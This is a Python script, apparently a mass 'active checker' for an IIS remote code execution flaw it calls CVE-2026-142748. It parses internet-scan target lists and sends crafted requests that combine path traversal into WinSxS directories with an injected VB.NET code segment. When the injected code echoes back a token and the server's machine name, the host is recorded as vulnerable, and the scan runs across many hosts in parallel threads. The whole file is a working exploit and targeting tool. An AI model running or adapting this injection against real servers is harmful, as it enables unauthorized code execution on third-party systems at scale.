#!/usr/bin/env python3
"""
NemesIIS-CVE-2026-142748 — multi-target FAST active checker
- Prints numbered concise progress for every reachable device
- Status: VULN / ALIVE / DOWN
- Active VB marker confirmation (NEMESIIS-RCE:<token>:<hostname>)
"""

import argparse
import concurrent.futures
import datetime
import ipaddress
import json
import os
import re
import socket
import ssl
import sys
import threading
import uuid
from dataclasses import dataclass, field
from urllib.parse import urlsplit

LS = "\u2028"
LQ = "\u201c"
RQ = "\u201d"
RCE_PREFIX = "NEMESIIS-RCE:"
TOKEN_HEADER = "X-NT"
DOTS_DEFAULT = 8
PATHINFO_PAD = "s" * 42
PATHINFO_QUERY = "?x"
WINSXS_PREFIX = "Windows/WinSxS/"
MAX_SEGMENT = 260

SAFE = frozenset(
    "abcdefghijklmnopqrstuvwxyz"
    "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    "0123456789-._~!$'()*+,;=:@&"
)

_print_lock = threading.Lock()
_counter_lock = threading.Lock()


def log_always(msg):
    with _print_lock:
        print(msg, flush=True)


@dataclass
class Target:
    ip: str
    port: int | None
    name: str
    base_url: str
    base_path: str = ""


@dataclass
class Result:
    ip: str
    port: int | None
    name: str
    base_url: str
    status: str = "DOWN"         # VULN / ALIVE / DOWN
    vulnerable: bool = False
    winsxs: str | None = None
    device: str | None = None
    token: str | None = None
    reason: str = ""
    details: dict = field(default_factory=dict)


def parse_ip(raw):
    if raw is None:
        return None
    if isinstance(raw, int):
        try:
            return str(ipaddress.IPv4Address(raw))
        except Exception:
            return str(raw)
    s = str(raw).strip()
    if s.isdigit() and len(s) > 5:
        try:
            v = int(s)
            if 0 <= v <= 0xFFFFFFFF:
                return str(ipaddress.IPv4Address(v))
        except Exception:
            pass
    return s or None


def clean_name(v):
    if not v:
        return ""
    return re.sub(r"\s+", " ", str(v)).strip()[:120]


def to_target(entry):
    if isinstance(entry, (str, int)):
        ip = parse_ip(entry)
        if not ip:
            raise ValueError("empty target")
        return Target(ip=ip, port=None, name=ip, base_url=f"http://{ip}")

    if not isinstance(entry, dict):
        raise ValueError(f"unsupported type: {type(entry).__name__}")

    ip = parse_ip(
        entry.get("ip_str") or entry.get("ip") or
        entry.get("host") or entry.get("target")
    )
    if not ip:
        raise ValueError("record has no IP")

    port = entry.get("port")
    if isinstance(port, str) and port.isdigit():
        port = int(port)
    elif not isinstance(port, int):
        port = None

    if "://" in ip:
        u = urlsplit(ip)
        return Target(
            ip=u.hostname or ip, port=u.port, name=u.hostname or ip,
            base_url=f"{u.scheme}://{u.netloc}", base_path=u.path or ""
        )

    ssl_flag = bool(entry.get("ssl") or entry.get("https")) or port in (443, 8443, 4443)
    scheme = "https" if ssl_flag else "http"
    base_url = f"{scheme}://{ip}:{port}" if port else f"{scheme}://{ip}"

    http_obj = entry.get("http") if isinstance(entry.get("http"), dict) else {}
    hostnames = entry.get("hostnames") or []
    domains = entry.get("domains") or []

    cands = []
    if isinstance(hostnames, list) and hostnames:
        cands.append(hostnames[0])
    if isinstance(domains, list) and domains:
        cands.append(domains[0])
    cands += [
        http_obj.get("title"), http_obj.get("host"),
        entry.get("title"), entry.get("product"),
        entry.get("org"), entry.get("isp"),
    ]

    name = None
    for c in cands:
        s = clean_name(c)
        if s:
            name = s
            break
    if not name:
        name = f"{ip}:{port}" if port else ip

    return Target(ip=ip, port=port, name=name, base_url=base_url)


def iter_json_objects(path):
    dec = json.JSONDecoder()
    with open(path, "r", encoding="utf-8-sig", errors="replace") as f:
        buf = ""
        while True:
            chunk = f.read(1 << 20)
            if not chunk:
                break
            buf += chunk
            while True:
                i, n = 0, len(buf)
                while i < n and buf[i] in " \t\r\n":
                    i += 1
                if i >= n:
                    buf = ""
                    break
                try:
                    obj, end = dec.raw_decode(buf, i)
                except json.JSONDecodeError:
                    buf = buf[i:]
                    break
                yield obj
                buf = buf[end:]
        rest = buf.strip()
        if rest:
            obj, _ = dec.raw_decode(rest)
            yield obj


def load_targets(path):
    raw = []
    for obj in iter_json_objects(path):
        if isinstance(obj, list):
            raw.extend(obj)
        elif isinstance(obj, dict) and isinstance(obj.get("targets"), list):
            raw.extend(obj["targets"])
        else:
            raw.append(obj)

    targets, seen = [], set()
    for e in raw:
        try:
            t = to_target(e)
        except Exception:
            continue
        k = (t.ip, t.port)
        if k not in seen:
            seen.add(k)
            targets.append(t)
    if not targets:
        raise ValueError("no valid targets")
    return targets


def load_winsxs(path):
    if not path or not os.path.isfile(path):
        return []
    with open(path, "r", encoding="utf-8-sig", errors="replace") as f:
        raw = f.read()

    carriers, seen = [], set()
    for line in raw.splitlines():
        s = line.split("#", 1)[0].strip().replace("\\", "/")
        if "/WinSxS/" in s:
            s = s.split("/WinSxS/", 1)[1].strip("/")
        if s and s not in seen:
            seen.add(s)
            carriers.append(s)

    def priority(c):
        p = 0
        if "arm64" in c:
            p += 20
        if "amd64" in c or "x64" in c:
            p += 1
        elif "x86" in c:
            p += 2
        if "netfx-" in c:
            p -= 3
        return p

    carriers.sort(key=priority)
    return carriers


def pct(text):
    out = []
    for ch in text:
        if ch in SAFE:
            out.append(ch)
        else:
            for b in ch.encode("utf-8"):
                out.append("%%%02X" % b)
    return "".join(out)


def payload_check_text():
    head = RQ + ",1)"
    body = [
        "Dim r=HttpContext.Current.Response",
        "r.Write(" + LQ + RCE_PREFIX + RQ +
        " & HttpContext.Current.Request.Headers(" + LQ + TOKEN_HEADER + RQ + ")" +
        " & " + LQ + ":" + RQ + " & System.Environment.MachineName)",
        "r.End",
    ]
    lines = [
        head, "#If P=0", "End Sub", "Shared Sub New", *body,
        "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf",
    ]
    return LS.join(lines)


def make_segment(body, nonce):
    seg = body + LS + "'" + nonce
    for bad in ("/", "?", "\\", "\r", "\n", "\x00"):
        if bad in seg:
            raise ValueError("bad char in payload")
    if len(seg) > MAX_SEGMENT:
        raise ValueError("segment too long")
    return seg


def build_path(target_rel, base_path, segment, dots=DOTS_DEFAULT):
    comps = target_rel.split("/")
    depth = 1 + dots + len(comps) + 1
    suffix = "/..." * dots + "/" + target_rel
    return (
        base_path.rstrip("/") + "/(X(A))/" + pct(segment) + suffix +
        "/" + PATHINFO_PAD + "/..?" + "\\.." * depth + PATHINFO_QUERY
    )


class RawHTTPClient:
    def __init__(self, base_url, verify_tls=False):
        u = urlsplit(base_url)
        self.scheme = u.scheme or "http"
        self.host = u.hostname
        self.port = u.port or (443 if self.scheme == "https" else 80)
        self.host_header = u.netloc
        self.verify_tls = verify_tls
        self.sock = None

    def close(self):
        if self.sock:
            try:
                self.sock.close()
            except OSError:
                pass
            self.sock = None

    def connect(self, connect_timeout=3.0):
        self.close()
        sock = socket.create_connection((self.host, self.port), timeout=connect_timeout)
        if self.scheme == "https":
            ctx = ssl.create_default_context()
            if not self.verify_tls:
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=self.host)
        self.sock = sock

    def _read_until(self, marker: bytes, max_bytes=65536):
        buf = b""
        while marker not in buf and len(buf) < max_bytes:
            data = self.sock.recv(4096)
            if not data:
                break
            buf += data
        return buf

    def request(self, path, headers, read_timeout=4.0, marker_check: bytes | None = None):
        if not self.sock:
            self.connect()
        self.sock.settimeout(read_timeout)

        lines = [
            f"GET {path} HTTP/1.1",
            f"Host: {self.host_header}",
            "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "Accept: */*",
            "Accept-Encoding: identity",
            "Connection: keep-alive",
        ]
        for k, v in headers.items():
            lines.append(f"{k}: {v}")
        self.sock.sendall(("\r\n".join(lines) + "\r\n\r\n").encode("ascii"))

        raw = self._read_until(b"\r\n\r\n", 16384)
        idx = raw.find(b"\r\n\r\n")
        if idx == -1:
            found = bool(marker_check and marker_check in raw)
            self.close()
            return 0, {}, raw, found

        head_bytes, rest = raw[:idx], raw[idx + 4:]
        head_lines = head_bytes.decode("latin-1", "replace").split("\r\n")
        status = 0
        if head_lines:
            parts = head_lines[0].split(" ", 2)
            if len(parts) >= 2 and parts[1].isdigit():
                status = int(parts[1])

        rh = {}
        for h in head_lines[1:]:
            if ":" in h:
                k, v = h.split(":", 1)
                rh[k.strip().lower()] = v.strip()

        body = rest
        found = bool(marker_check and marker_check in body)
        if found:
            return status, rh, body, True

        close_after = "close" in rh.get("connection", "").lower()
        clen = rh.get("content-length")
        chunked = "chunked" in rh.get("transfer-encoding", "").lower()

        if clen and clen.isdigit():
            need = int(clen)
            while len(body) < need:
                try:
                    data = self.sock.recv(min(8192, need - len(body)))
                except socket.timeout:
                    break
                if not data:
                    close_after = True
                    break
                body += data
                if marker_check and marker_check in body:
                    found = True
                    break
        elif chunked:
            while not (b"\r\n0\r\n\r\n" in body or body.endswith(b"0\r\n\r\n")):
                try:
                    data = self.sock.recv(8192)
                except socket.timeout:
                    break
                if not data:
                    close_after = True
                    break
                body += data
                if marker_check and marker_check in body:
                    found = True
                    break
        else:
            self.sock.settimeout(0.3)
            while len(body) < 8192:
                try:
                    data = self.sock.recv(4096)
                except socket.timeout:
                    break
                if not data:
                    close_after = True
                    break
                body += data
                if marker_check and marker_check in body:
                    found = True
                    break

        if close_after:
            self.close()
        return status, rh, body, found


def check_target(t, carriers, timeout, verify_tls=False):
    res = Result(ip=t.ip, port=t.port, name=t.name, base_url=t.base_url)
    body_text = payload_check_text()
    client = RawHTTPClient(t.base_url, verify_tls=verify_tls)

    try:
        client.connect(connect_timeout=min(3.0, timeout))
    except Exception as e:
        res.status = "DOWN"
        res.reason = f"connect failed: {type(e).__name__}"
        return res

    try:
        for winsxs_dir in carriers:
            nonce = uuid.uuid4().hex[:8]
            token = uuid.uuid4().hex
            try:
                segment = make_segment(body_text, nonce)
            except ValueError:
                continue

            target_rel = WINSXS_PREFIX + winsxs_dir + "/default.aspx"
            path = build_path(target_rel, t.base_path, segment)
            marker = (RCE_PREFIX + token + ":").encode("ascii")

            try:
                if not client.sock:
                    client.connect(connect_timeout=min(3.0, timeout))
                status, rh, body, found = client.request(
                    path, {TOKEN_HEADER: token},
                    read_timeout=timeout, marker_check=marker
                )
            except Exception:
                try:
                    client.connect(connect_timeout=min(2.0, timeout))
                    status, rh, body, found = client.request(
                        path, {TOKEN_HEADER: token},
                        read_timeout=timeout, marker_check=marker
                    )
                except Exception:
                    res.status = "DOWN" if res.status == "DOWN" else "ALIVE"
                    return res

            # If we got any HTTP response, the device is reachable
            if status > 0:
                res.status = "ALIVE"

            if found:
                text = body.decode("latin-1", "replace")
                tail = text.split(marker.decode("ascii"), 1)[1]
                hostname = re.split(r"[\s<>&\"']", tail, maxsplit=1)[0]

                res.status = "VULN"
                res.vulnerable = True
                res.winsxs = winsxs_dir
                res.device = hostname or winsxs_dir
                res.token = token
                res.reason = f"{res.device} @ {winsxs_dir}"
                return res

        if res.status == "ALIVE":
            res.reason = "reachable, not vulnerable"
        else:
            res.reason = "no response"
        return res
    finally:
        client.close()


def write_output(path, vulnerable, total):
    parent = os.path.dirname(os.path.abspath(path))
    if parent:
        os.makedirs(parent, exist_ok=True)

    if path.lower().endswith(".txt"):
        with open(path, "w", encoding="utf-8") as f:
            for idx, r in enumerate(vulnerable, 1):
                target = f"{r.ip}:{r.port}" if r.port else r.ip
                f.write(
                    f"{idx}- {r.device or r.name} | {target} | {r.winsxs}\n"
                )
        return

    payload = {
        "tool": "nemesiis-active-check-fast",
        "scanned_at": datetime.datetime.now(datetime.timezone.utc)
        .strftime("%Y-%m-%dT%H:%M:%SZ"),
        "total_targets": total,
        "vulnerable_count": len(vulnerable),
        "vulnerable_devices": [
            {
                "id": idx, "ip": r.ip, "port": r.port, "name": r.name,
                "device": r.device, "winsxs": r.winsxs,
                "base_url": r.base_url, "reason": r.reason,
            }
            for idx, r in enumerate(vulnerable, 1)
        ],
    }
    with open(path, "w", encoding="utf-8") as f:
        json.dump(payload, f, indent=2, ensure_ascii=False)


def main():
    p = argparse.ArgumentParser(
        description="Fast active checker for CVE-2026-142748 (NemesIIS)"
    )
    p.add_argument("--targets", "-t", required=True)
    p.add_argument("--output", "-o", required=True)
    p.add_argument("--winsxs", default=os.path.join(
        os.path.dirname(os.path.abspath(__file__)), "winsxs.txt"))
    p.add_argument("--threads", "-T", type=int, default=32)
    p.add_argument("--timeout", type=float, default=6.0)
    p.add_argument("--verify-tls", action="store_true")
    args = p.parse_args()

    targets = load_targets(args.targets)
    carriers = load_winsxs(args.winsxs)

    if not carriers:
        log_always(f"[!] no WinSxS carriers loaded from {args.winsxs}")
        return 2

    log_always(f"[*] targets: {len(targets)} | carriers: {len(carriers)} | "
               f"threads: {args.threads} | timeout: {args.timeout}s")

    vulnerable = []
    done_counter = 0

    def work(t):
        return check_target(t, carriers, args.timeout, args.verify_tls)

    with concurrent.futures.ThreadPoolExecutor(max_workers=args.threads) as pool:
        futures = [pool.submit(work, t) for t in targets]
        for fut in concurrent.futures.as_completed(futures):
            try:
                res = fut.result()
            except Exception as e:
                continue

            with _counter_lock:
                done_counter += 1
                num = done_counter

            tgt = f"{res.ip}:{res.port}" if res.port else res.ip

            if res.status == "VULN":
                vulnerable.append(res)
                log_always(
                    f"[{num:>3}/{len(targets)}] VULN   {tgt:<22} -> {res.reason}"
                )
            elif res.status == "ALIVE":
                log_always(
                    f"[{num:>3}/{len(targets)}] ALIVE  {tgt:<22} -> reachable (not vuln)"
                )
            else:
                log_always(
                    f"[{num:>3}/{len(targets)}] DOWN   {tgt:<22} -> no response"
                )

    vulnerable.sort(key=lambda r: (r.device or r.name or "", r.ip))
    write_output(args.output, vulnerable, len(targets))

    log_always("")
    log_always(f"[*] Vulnerable: {len(vulnerable)}/{len(targets)}")
    log_always(f"[*] Saved to  : {args.output}")
    return 0


if __name__ == "__main__":
    sys.exit(main())